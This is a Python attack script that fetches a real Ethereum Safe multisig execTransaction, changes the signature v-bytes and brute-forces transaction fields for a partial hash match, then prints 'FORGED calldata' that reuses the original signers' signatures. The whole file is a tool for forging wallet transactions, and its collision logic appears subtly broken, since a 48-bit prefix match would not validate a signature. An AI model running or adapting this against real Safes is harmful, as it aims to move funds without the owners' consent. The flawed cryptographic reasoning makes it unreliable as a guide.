#!/usr/bin/env python3
"""
safe_doublehash_collision_v5.py
================================
Adds  --tx-id 0x<hash>  to auto-extract all fields + signatures from a
mainnet Safe execTransaction via RPC / Etherscan.

Env vars used:
  RPC_MAINNET         – https://… JSON-RPC endpoint
  ETHERSCAN_API_KEY   – if --etherscan is set (optional)

If --tx-id is absent, behaves like v4_fix1.
"""
import os, sys, json, argparse, getpass, re, requests, rlp, eth_rlp, binascii
from typing import List, Tuple
from eth_utils import (
    keccak, encode_hex, to_int, to_bytes, to_checksum_address, big_endian_to_int
)
from eth_abi import encode as abi_encode, decode as abi_decode
from tqdm import tqdm

# ---------- constants ---------------------------------------------------------
PREFIX_EIP712 = b"\x19\x01"
PREFIX_EIP191 = bytes.fromhex("19457468657265756d205369676e6564204d6573736167653a0a3332")
SAFE_TX_TYPEHASH = bytes.fromhex(
    "bb8310d486368db6bd6f849402fdd73ad53d316b5a4b2644ad6efe0f941286d8"
)
EXEC_TX_SIG = "execTransaction(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address,bytes)"
EXEC_TX_SELECTOR = keccak(EXEC_TX_SIG.encode())[:4]  # 0x6a761202

ABI_TYPES = [
    "address",  # to
    "uint256",  # value
    "bytes",    # data
    "uint8",    # operation
    "uint256",  # safeTxGas
    "uint256",  # baseGas
    "uint256",  # gasPrice
    "address",  # gasToken
    "address",  # refundReceiver
    "bytes"     # signatures
]

# ---------- helpers -----------------------------------------------------------
def keccak256(x: bytes) -> bytes: return keccak(x)

def parse_hex_bytes(h: str) -> bytes:
    h = re.sub(r"\s+", "", h)
    if h.startswith("0x"): h = h[2:]
    if len(h) % 2: h = "0" + h
    return bytes.fromhex(h)

def parse_domain(dom_hex: str) -> bytes:
    b = parse_hex_bytes(dom_hex)
    if len(b) != 32:
        b = b.rjust(32, b"\x00") if len(b) < 32 else b[-32:]
    assert len(b) == 32
    return b

def encode_struct(tx) -> bytes:
    return abi_encode(
        ["bytes32","address","uint256","bytes32","uint8","uint256","uint256","uint256","address","address","uint256"],
        [SAFE_TX_TYPEHASH, tx["to"], tx["value"], keccak256(tx["data"]), tx["operation"],
         tx["safeTxGas"], tx["baseGas"], tx["gasPrice"], tx["gasToken"],
         tx["refundReceiver"], tx["nonce"]]
    )

def encode_tx_data(tx, domain):  # -> (txHashData, safeTxHash)
    s = keccak256(encode_struct(tx))
    return PREFIX_EIP712 + domain + s, s

def mutated_digest(tx_hash: bytes) -> bytes:
    return keccak256(PREFIX_EIP191 + tx_hash)

def parse_mutables(lst: List[str]) -> List[Tuple[str,int,int]]:
    out=[]
    for spec in lst:
        if spec=="nonce": out.append(("nonce",0,4))
        else:
            f,o,l = spec.split(":"); out.append((f,int(o),int(l)))
    return out

def apply_mut(tx, spec, ctr):
    for field,o,l in spec:
        if field=="nonce": tx["nonce"]=ctr
        elif field in ("safeTxGas","baseGas"):
            mask=(1<<(8*l))-1
            tx[field]=(tx[field]&~mask)|(ctr&mask)
        elif field=="data":
            b=bytearray(tx["data"]); b[o:o+l]=ctr.to_bytes(l,"little"); tx["data"]=bytes(b)

def get_signatures(cli_val):
    if cli_val: sig_hex=cli_val
    else: sig_hex=getpass.getpass("Paste concatenated signatures (0x…): ").strip()
    if not sig_hex.startswith("0x"): sig_hex="0x"+sig_hex
    sig_bytes=parse_hex_bytes(sig_hex)
    if len(sig_bytes)%65: sys.exit("Signature blob length must be multiple of 65")
    return sig_bytes

def patch_v(sig_bytes):
    b=bytearray(sig_bytes)
    for i in range(0,len(b),65):
        if b[i+64] in (27,28): b[i+64]+=4
    return bytes(b)

# ---------- RPC / etherscan extraction ---------------------------------------
def fetch_tx(txid: str, use_etherscan=False):
    if use_etherscan:
        key=os.environ.get("ETHERSCAN_API_KEY")
        if not key: sys.exit("ETHERSCAN_API_KEY env var not set")
        url=f"https://api.etherscan.io/api?module=proxy&action=eth_getTransactionByHash&txhash={txid}&apikey={key}"
        j=requests.get(url,timeout=15).json()
        if j["result"] is None: sys.exit("Tx not found on Etherscan")
        return j["result"]
    # RPC fallback
    rpc=os.environ.get("RPC_MAINNET")
    if not rpc: sys.exit("RPC_MAINNET env var not set")
    payload={"jsonrpc":"2.0","id":1,"method":"eth_getTransactionByHash","params":[txid]}
    j=requests.post(rpc,json=payload,timeout=15).json()
    if j.get("error"): sys.exit(f"RPC error: {j['error']}")
    if j["result"] is None: sys.exit("Tx not found on RPC")
    return j["result"]

def decode_exec_tx(input_hex: str):
    data=parse_hex_bytes(input_hex)
    if data[:4]!=EXEC_TX_SELECTOR:
        sys.exit("Provided tx is not execTransaction")
    params=abi_decode(ABI_TYPES, data[4:])
    keys=["to","value","data","operation","safeTxGas","baseGas","gasPrice","gasToken","refundReceiver","signatures"]
    return dict(zip(keys,params))

# ---------- main -------------------------------------------------------------
def main():
    pa=argparse.ArgumentParser()
    pa.add_argument("--target", help="txHash_L (0x…)")
    pa.add_argument("--domain", help="domainSeparator (0x…32 bytes)")
    pa.add_argument("--tx-id","-t", help="pull everything from this tx hash")
    pa.add_argument("--etherscan",action="store_true",help="fetch via Etherscan instead of RPC")
    pa.add_argument("--prefixbits",type=int,default=48)
    pa.add_argument("--mut",action="append",default=["nonce"])
    pa.add_argument("--max-tries",type=int,default=2**32)
    pa.add_argument("--sigs",help="concatenated signatures hex (only if --tx-id not used)")
    # manual template flags kept for non --tx-id mode
    pa.add_argument("--to"); pa.add_argument("--value",type=int);
    pa.add_argument("--data"); pa.add_argument("--operation",type=int); pa.add_argument("--safeTxGas",type=int)
    pa.add_argument("--baseGas",type=int); pa.add_argument("--gasPrice",type=int)
    pa.add_argument("--gasToken"); pa.add_argument("--refundReceiver")
    args=pa.parse_args()

    # ---------------- extract / build tx -----------------
    if args.tx_id:
        tx_json=fetch_tx(args.tx_id,args.etherscan)
        decoded=decode_exec_tx(tx_json["input"])
        sig_blob=decoded.pop("signatures")
        patched_sigs=patch_v(sig_blob)
        base_tx=dict(
            to=decoded["to"],
            value=decoded["value"],
            data=decoded["data"],
            operation=decoded["operation"],
            safeTxGas=decoded["safeTxGas"],
            baseGas=decoded["baseGas"],
            gasPrice=decoded["gasPrice"],
            gasToken=decoded["gasToken"],
            refundReceiver=decoded["refundReceiver"],
            nonce=int(tx_json["nonce"],16),
        )
        if not args.domain or not args.target:
            sys.exit("With --tx-id you must still supply --domain and --target")
    else:
        if not (args.domain and args.target):
            sys.exit("Manual mode requires --domain and --target")
        patched_sigs = patch_v(get_signatures(args.sigs))
        base_tx=dict(
            to=parse_hex_bytes(args.to),
            value=args.value,
            data=parse_hex_bytes(args.data),
            operation=args.operation,
            safeTxGas=args.safeTxGas,
            baseGas=args.baseGas,
            gasPrice=args.gasPrice,
            gasToken=parse_hex_bytes(args.gasToken),
            refundReceiver=parse_hex_bytes(args.refundReceiver),
            nonce=0,
        )

    target_digest=parse_hex_bytes(args.target)
    domain=parse_domain(args.domain)
    mut_spec=parse_mutables(args.mut)
    mask=(1<<args.prefixbits)-1; tgt_int=to_int(target_digest)&mask

    for ctr in tqdm(range(args.max_tries),unit=" try"):
        tx=base_tx.copy(); apply_mut(tx,mut_spec,ctr)
        txHashData,safeTxHash=encode_tx_data(tx,domain)
        txHash=keccak256(txHashData); mutD=mutated_digest(txHash)
        if (to_int(mutD)&mask)==tgt_int:
            print("\n== COLLISION ==")
            print("counter :",ctr); print("mutated :",encode_hex(mutD))
            print("target  :",encode_hex(target_digest))
            print("txHashData :",encode_hex(txHashData))
            calldata=EXEC_TX_SELECTOR+abi_encode(ABI_TYPES[:-1]+["bytes"],  # last param signatures
                [tx['to'],tx['value'],tx['data'],tx['operation'],tx['safeTxGas'],
                 tx['baseGas'],tx['gasPrice'],tx['gasToken'],tx['refundReceiver'],
                 patched_sigs])
            print("\nFORGED calldata:\n",encode_hex(calldata)); break
    else: print("[-] No match")

if __name__=="__main__": main()
